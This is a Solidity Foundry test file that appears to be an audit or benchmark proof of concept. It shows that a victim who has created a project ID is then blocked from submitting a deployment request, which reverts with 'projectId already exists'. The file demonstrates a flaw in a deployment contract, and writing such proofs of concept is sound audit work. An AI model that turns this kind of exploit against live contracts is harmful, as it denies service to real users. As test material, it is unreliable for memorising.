// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_110_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        _victim(victim);

        vm.prank(victim);
        bytes32 pid = blueprint.createProjectID();
        assertEq(blueprint.getLatestUserProjectID(victim), pid, "latest project not set");

        (bool ok, bytes memory ret) = _attemptDeployment(victim, pid);
        assertFalse(ok, "deployment request unexpectedly succeeded");
        assertEq(_revertString(ret), "projectId already exists", "unexpected revert reason");
    }

    function _attemptDeployment(address victim, bytes32 pid) private returns (bool, bytes memory) {
        vm.prank(victim);
        return address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)",
                pid,
                "base64Proposal",
                "https://server"
            )
        );
    }

    function _revertString(bytes memory data) private pure returns (string memory) {
        if (data.length < 68) return "";
        assembly {
            data := add(data, 0x04)
        }
        return abi.decode(data, (string));
    }
}
